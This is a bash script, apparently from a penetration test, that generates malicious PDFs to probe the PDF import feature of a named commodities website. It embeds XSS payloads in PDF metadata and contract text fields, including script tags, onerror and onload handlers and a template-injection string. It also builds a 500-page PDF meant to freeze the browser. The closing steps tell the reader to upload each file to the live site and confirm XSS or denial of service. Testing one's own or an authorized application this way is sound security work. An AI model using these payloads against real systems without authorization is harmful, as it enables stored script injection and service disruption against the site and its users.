#!/bin/bash
# ============================================================
# SURAGRO / smcommodities.com — Malicious PDF Generator
# Creates test PDFs to probe the PDF.js import feature
# Run from Kali VM (requires exiftool and python3)
# ============================================================

OUT="./malicious-pdfs"
mkdir -p "$OUT"

echo "=== Creating test PDFs for SURAGRO PDF import ==="

# 1. PDF with XSS in metadata
echo "--- [1] XSS in PDF metadata ---"
python3 -c "
# Minimal valid PDF with injected metadata
pdf = b'''%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj

2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj

3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]
   /Contents 4 0 R /Resources << >> >>
endobj

4 0 obj
<< /Length 44 >>
stream
BT /F1 12 Tf 100 700 Td (Test PDF) Tj ET
endstream
endobj

5 0 obj
<< /Title (<script>alert(\"pdf-xss\")</script>)
   /Author (<img src=x onerror=alert(\"author-xss\")>)
   /Subject (Test<svg/onload=alert(1)>)
   /Producer (XSS-Test-Producer)
>>
endobj

xref
0 6
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000232 00000 n
0000000326 00000 n

trailer
<< /Size 6 /Root 1 0 R /Info 5 0 R >>
startxref
520
%%EOF'''
with open('$OUT/01-xss-metadata.pdf', 'wb') as f:
    f.write(pdf)
print('  Created: 01-xss-metadata.pdf')
"

# 2. PDF with XSS in text content (targeting regex extraction)
echo "--- [2] XSS in PDF text content ---"
python3 -c "
# SURAGRO extracts contract data via regex from PDF text
# Inject XSS into fields the app expects to find
content = '''Contract No: <img src=x onerror=alert(1)>
Commodity: Soja<script>alert(\"commodity-xss\")</script>
Buyer: Test\"><svg/onload=alert(document.domain)>
Seller: Normal Company S.A.
Price: 450.00 USD/MT
Incoterm: FOB<details/open/ontoggle=alert(1)>
Quantity: 5000 MT
Port: Paranagua
Vessel: MV Test Ship
B/L: MSKU1234567<img src=x onerror=alert(\"bl-xss\")>
Invoice: FAC-001\"><script>alert(\"inv\")</script>
'''

import struct
stream = f'BT /F1 10 Tf 72 720 Td ({content}) Tj ET'.encode()
pdf = f'''%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 4 0 R/Resources<</Font<</F1<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>>>>>>>endobj
4 0 obj<</Length {len(stream)}>>
stream
{stream.decode()}
endstream
endobj
xref
0 5
0000000000 65535 f
0000000009 00000 n
0000000052 00000 n
0000000101 00000 n
0000000290 00000 n
trailer<</Size 5/Root 1 0 R>>
startxref
{350 + len(stream)}
%%EOF'''.encode()

with open('$OUT/02-xss-content.pdf', 'wb') as f:
    f.write(pdf)
print('  Created: 02-xss-content.pdf')
"

# 3. Oversized PDF (DoS via PDF.js parsing)
echo "--- [3] Large PDF for resource exhaustion ---"
python3 -c "
# Create a PDF with many pages to test client-side DoS
pages = []
kids = []
obj_num = 4
for i in range(500):
    pages.append(f'{obj_num} 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]>>endobj')
    kids.append(f'{obj_num} 0 R')
    obj_num += 1

pdf = f'''%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[{' '.join(kids)}]/Count {len(pages)}>>endobj
3 0 obj<</Length 0>>stream
endstream
endobj
{chr(10).join(pages)}
xref
0 {obj_num}
0000000000 65535 f
''' + '\\n'.join([f'0000000{100+i*70:03d} 00000 n ' for i in range(obj_num-1)])
pdf += f'''
trailer<</Size {obj_num}/Root 1 0 R>>
startxref
99999
%%EOF'''

with open('$OUT/03-dos-large.pdf', 'wb') as f:
    f.write(pdf.encode())
print('  Created: 03-dos-large.pdf (500 pages)')
"

# 4. If exiftool is available, also inject via metadata tool
if command -v exiftool &>/dev/null; then
    echo "--- [4] exiftool metadata injection ---"
    # Copy a clean PDF first if one exists, else use our generated one
    cp "$OUT/01-xss-metadata.pdf" "$OUT/04-exiftool-xss.pdf"
    exiftool -Title='<script>alert("exiftool-title")</script>' \
             -Author='"><img src=x onerror=alert(1)>' \
             -Subject='{{constructor.constructor("alert(1)")()}}' \
             -overwrite_original \
             "$OUT/04-exiftool-xss.pdf" 2>/dev/null
    echo "  Created: 04-exiftool-xss.pdf"
else
    echo "--- [4] exiftool not found — install with: sudo apt install libimage-exiftool-perl ---"
fi

echo ""
echo "=== PDFs created in $OUT/ ==="
echo ""
echo "INSTRUCTIONS:"
echo "  1. Open https://smcommodities.com in your browser"
echo "  2. Navigate to any section with PDF import (Importar)"
echo "  3. Upload each PDF and observe:"
echo "     - Does an alert() box pop up? → XSS confirmed"
echo "     - Does the extracted data contain raw HTML? → Potential stored XSS"
echo "     - Does the browser freeze on the large PDF? → DoS confirmed"
echo "  4. After import, navigate away and back — check for stored XSS"
